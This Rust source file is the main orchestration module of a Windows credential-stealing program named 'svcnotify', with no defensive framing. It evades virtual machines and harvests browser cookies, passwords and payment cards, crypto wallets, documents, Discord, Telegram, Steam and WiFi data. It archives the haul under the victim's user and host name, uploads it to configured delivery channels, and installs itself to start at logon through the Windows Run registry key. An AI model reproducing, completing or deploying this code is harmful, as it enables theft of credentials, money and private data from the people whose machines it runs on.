//! Orchestration: mutex, anti-VM, collection, archiving, delivery, persistence.

pub mod browser;
pub mod config;
pub mod docs;
pub mod discord;
pub mod dpapi;
pub mod firefox;
pub mod paths;
pub mod steam;
pub mod sysinfo;
pub mod telegram;
pub mod upload;
pub mod util;
pub mod wallet;
pub mod wifi;
pub mod zip;

use std::fs;
use std::path::{Path, PathBuf};

use config::Config;
use windows_sys::Win32::Foundation::{GetLastError, ERROR_ALREADY_EXISTS};
use windows_sys::Win32::System::Registry::{
    RegCloseKey, RegCreateKeyExW, RegSetValueExW, HKEY_CURRENT_USER, KEY_SET_VALUE, REG_OPTION_NON_VOLATILE,
    REG_SZ,
};
use windows_sys::Win32::System::Threading::CreateMutexW;

pub struct Options {
    dry_run: bool,
    no_upload: bool,
    keep: bool,
    force: bool,
}

pub fn cli() {
    let mut options = Options { dry_run: false, no_upload: false, keep: false, force: false };
    for arg in std::env::args().skip(1) {
        match arg.as_str() {
            "--dry-run" => {
                options.dry_run = true;
                options.no_upload = true;
                options.keep = true;
            }
            "--no-upload" => options.no_upload = true,
            "--keep" => options.keep = true,
            "--force" => options.force = true,
            "--help" | "-h" => {
                println!("svcnotify [--dry-run] [--no-upload] [--keep] [--force]");
                return;
            }
            _ => {}
        }
    }
    let cfg = Config::from_env();
    run(&cfg, &options);
}

fn acquire_mutex(name: &str) -> bool {
    unsafe {
        let wide: Vec<u16> = name.encode_utf16().chain(std::iter::once(0)).collect();
        let handle = CreateMutexW(std::ptr::null(), 0, wide.as_ptr());
        if handle.is_null() {
            return true;
        }
        GetLastError() != ERROR_ALREADY_EXISTS
    }
}

fn wide(value: &str) -> Vec<u16> {
    value.encode_utf16().chain(std::iter::once(0)).collect()
}

fn persist(exe_name: &str) -> Result<(), String> {
    let current = std::env::current_exe().map_err(|e| e.to_string())?;
    let dir = paths::appdata().join("svcnotify");
    fs::create_dir_all(&dir).map_err(|e| e.to_string())?;
    let target = dir.join(exe_name);
    fs::copy(&current, &target).map_err(|e| e.to_string())?;

    let mut key: windows_sys::Win32::System::Registry::HKEY = std::ptr::null_mut();
    let subkey = wide("Software\\Microsoft\\Windows\\CurrentVersion\\Run");
    let status = unsafe {
        RegCreateKeyExW(
            HKEY_CURRENT_USER,
            subkey.as_ptr(),
            0,
            std::ptr::null(),
            REG_OPTION_NON_VOLATILE,
            KEY_SET_VALUE,
            std::ptr::null(),
            &mut key,
            std::ptr::null_mut(),
        )
    };
    if status != 0 {
        return Err(format!("RegCreateKeyEx failed: {status}"));
    }
    let name = wide("svcnotify");
    let value = wide(&target.display().to_string());
    let bytes = unsafe { std::slice::from_raw_parts(value.as_ptr() as *const u8, value.len() * 2) };
    let status = unsafe { RegSetValueExW(key, name.as_ptr(), 0, REG_SZ, bytes.as_ptr(), bytes.len() as u32) };
    unsafe { RegCloseKey(key) };
    if status != 0 {
        return Err(format!("RegSetValueEx failed: {status}"));
    }
    util::log(&format!("persisted to {}", target.display()));
    Ok(())
}

fn summary(info: &sysinfo::Info, stats: &[(String, usize)], out_dir: &Path) -> String {
    let mut text = format!(
        "host={} user={} ip={}\n",
        info.host,
        info.user,
        info.fields.iter().find(|(k, _)| k == "ip").map(|(_, v)| v.as_str()).unwrap_or("?")
    );
    for (key, value) in info.fields.iter().filter(|(k, _)| matches!(k.as_str(), "os" | "cpu" | "ram" | "av")) {
        text.push_str(&format!("{key}={value}\n"));
    }
    for (name, count) in stats {
        text.push_str(&format!("{name}: {count}\n"));
    }
    text.push_str("files:\n");
    for entry in walk(out_dir) {
        if let Ok(meta) = fs::metadata(&entry) {
            let rel = entry.strip_prefix(out_dir).unwrap_or(&entry);
            text.push_str(&format!("  {} ({} B)\n", rel.display(), meta.len()));
        }
    }
    let _ = fs::write(out_dir.join("summary.txt"), &text);
    text
}

fn walk(dir: &Path) -> Vec<PathBuf> {
    let mut out = Vec::new();
    let Ok(entries) = fs::read_dir(dir) else { return out };
    for entry in entries.flatten() {
        let path = entry.path();
        if path.is_dir() {
            out.extend(walk(&path));
        } else {
            out.push(path);
        }
    }
    out.sort();
    out
}

fn run(cfg: &Config, options: &Options) {
    if cfg.anti_vm && !options.force && sysinfo::is_vm() {
        util::log("VM detected, aborting");
        return;
    }
    if !options.force && !acquire_mutex(&cfg.mutex) {
        util::log("another instance is running");
        return;
    }

    let staging = sysinfo::staging_dir();
    let out_dir = staging.join("data");
    if fs::create_dir_all(&out_dir).is_err() {
        util::log("cannot create staging");
        return;
    }

    let info = sysinfo::collect(&out_dir);
    let mut stats: Vec<(String, usize)> = Vec::new();

    if cfg.browsers {
        if let Ok((cookies, passwords, cards)) =
            util::guard("browsers", || Ok(browser::chromium::extract(&out_dir)))
        {
            util::log(&format!("browsers: {cookies} cookies, {passwords} passwords, {cards} cards"));
            stats.push(("cookies".into(), cookies));
            stats.push(("passwords".into(), passwords));
        }
    }
    if cfg.docs {
        let count = util::guard("documents", || Ok(docs::extract(&out_dir.join("Documents"), cfg.max_doc_bytes, cfg.max_doc_files)))
            .unwrap_or(0);
        util::log(&format!("documents: {count}"));
        stats.push(("documents".into(), count));
    }
    if cfg.wallets {
        let count = util::guard("wallets", || Ok(wallet::extract(&out_dir.join("Wallets"), cfg.wallet_max_bytes)))
            .unwrap_or(0);
        util::log(&format!("wallets: {count}"));
        stats.push(("wallets".into(), count));
    }
    if cfg.discord {
        let count = util::guard("discord", || Ok(discord::extract(&out_dir.join("Discord")))).unwrap_or(0);
        util::log(&format!("discord: {count}"));
        stats.push(("discord".into(), count));
    }
    if cfg.telegram {
        let total = util::guard("telegram", || Ok(telegram::extract(&out_dir.join("Telegram")))).unwrap_or(0);
        util::log(&format!("telegram: {total} bytes"));
    }
    if cfg.steam {
        let total = util::guard("steam", || Ok(steam::extract(&out_dir.join("Steam")))).unwrap_or(0);
        util::log(&format!("steam: {total} bytes"));
    }
    if cfg.wifi {
        let count = util::guard("wifi", || Ok(wifi::extract(&out_dir))).unwrap_or(0);
        util::log(&format!("wifi: {count}"));
        stats.push(("wifi".into(), count));
    }

    let text = summary(&info, &stats, &out_dir);
    let label = format!("{}@{}", info.user, info.host);
    let parts = zip::zip_dir(&out_dir, &staging.join(&label), upload::part_size(cfg));
    util::log(&format!("archive: {} part(s)", parts.len()));

    if !options.no_upload && cfg.has_channel() {
        let deliveries = upload::deliver(cfg, &parts, &text);
        if deliveries.iter().all(|d| d.result.is_err()) {
            util::log("all channels failed");
        }
    } else if !options.no_upload {
        util::log("no upload target configured");
    }

    if cfg.persist {
        if let Err(err) = persist("svcnotify.exe") {
            util::log(&format!("persistence: {err}"));
        }
    }

    if !options.keep && cfg.cleanup {
        let _ = fs::remove_dir_all(&staging);
    } else {
        util::log(&format!("kept: {}", staging.display()));
    }
    util::log("done");
}
